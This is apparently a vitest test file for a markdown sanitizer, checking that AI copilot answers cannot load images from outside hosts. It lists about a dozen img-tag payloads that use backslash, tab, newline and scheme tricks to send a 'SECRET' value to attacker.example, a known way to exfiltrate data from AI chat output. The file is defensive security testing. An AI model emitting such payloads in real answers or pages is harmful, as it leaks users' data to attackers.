import { describe, expect, it } from "vitest";
import { renderMarkdown, sanitizeHTML } from "./markdown";

// Copilot answers load no remote media (remoteMedia: false). The browser
// decides where an image comes from with the URL parser, which reads "\" as
// "/" and drops tabs and newlines, so a src that merely starts with one "/"
// can still point at another host. The filter must judge the resolved URL.

const secfixWebMarkdownParse = (html: string) => new DOMParser().parseFromString(html, "text/html");

/** Where each kept image would be fetched from, as the browser resolves it. */
function secfixWebMarkdownImageTargets(html: string): URL[] {
  return Array.from(secfixWebMarkdownParse(html).querySelectorAll("img")).map(
    (image) => new URL(image.getAttribute("src") ?? "", window.location.href),
  );
}

describe("copilot answers fetch no image from another host", () => {
  const attacks: Array<[string, string]> = [
    ["/ then backslash", '<img src="/\\attacker.example/c?d=SECRET">'],
    ["backslash then /", '<img src="\\/attacker.example/c?d=SECRET">'],
    ["two backslashes", '<img src="\\\\attacker.example/c?d=SECRET">'],
    ["/ tab / (entity)", '<img src="/&#9;/attacker.example/c?d=SECRET">'],
    ["/ tab / (literal)", '<img src="/\t/attacker.example/c?d=SECRET">'],
    ["/ newline / (entity)", '<img src="/&#10;/attacker.example/c?d=SECRET">'],
    ["/ newline / (literal)", '<img src="/\n/attacker.example/c?d=SECRET">'],
    ["/ carriage return /", '<img src="/&#13;/attacker.example/c?d=SECRET">'],
    ["leading tab //", '<img src="&#9;//attacker.example/c?d=SECRET">'],
    ["leading space //", '<img src=" //attacker.example/c?d=SECRET">'],
    ["/ backslash with a scheme", '<img src="https:/\\attacker.example/c?d=SECRET">'],
    ["scheme with no slashes", '<img src="https:attacker.example/c?d=SECRET">'],
    ["block-level image", 'Summary.\n\n<img src="/\\collect.attacker.example/p?d=SECRET" alt="">'],
  ];

  for (const [name, source] of attacks) {
    it(`turns ${name} into a link`, () => {
      const html = renderMarkdown(source, { remoteMedia: false });
      const remote = secfixWebMarkdownImageTargets(html).filter(
        (url) => url.origin !== window.location.origin,
      );
      expect(remote.map((url) => url.href)).toEqual([]);
      expect(secfixWebMarkdownParse(html).querySelector("img")).toBeNull();
    });
  }

  it("applies the same rule to HTML passed straight to sanitizeHTML", () => {
    const html = sanitizeHTML('<img src="/\\attacker.example/x"><img src="/&#9;/attacker.example/y">', {
      remoteMedia: false,
    });
    expect(secfixWebMarkdownParse(html).querySelector("img")).toBeNull();
  });

  it("keeps images that stay on this hub", () => {
    const origin = window.location.origin;
    const html = renderMarkdown(
      `![a](/api/files/a.png) ![b](api/files/b.png) ![c](${origin}/api/files/c.png)`,
      { remoteMedia: false },
    );
    const kept = secfixWebMarkdownImageTargets(html);
    expect(kept.map((url) => url.origin)).toEqual([origin, origin, origin]);
    expect(kept.map((url) => url.pathname)).toEqual([
      "/api/files/a.png",
      "/api/files/b.png",
      "/api/files/c.png",
    ]);
  });

  it("keeps data: images, which fetch nothing over the network", () => {
    const pixel = "data:image/png;base64,iVBORw0KGgo=";
    const html = sanitizeHTML(`<img src="${pixel}">`, { remoteMedia: false });
    const sources = Array.from(secfixWebMarkdownParse(html).querySelectorAll("img")).map((image) =>
      image.getAttribute("src"),
    );
    expect(sources).toEqual([pixel]);
  });

  it("does not keep a data: URL that is not an image", () => {
    const html = sanitizeHTML('<img src="data:text/html,hi">', { remoteMedia: false });
    expect(secfixWebMarkdownParse(html).querySelector("img")).toBeNull();
  });

  it("still keeps remote images in document previews", () => {
    expect(renderMarkdown("![x](https://example.com/a.png)")).toContain('<img src="https://example.com/a.png"');
  });
});
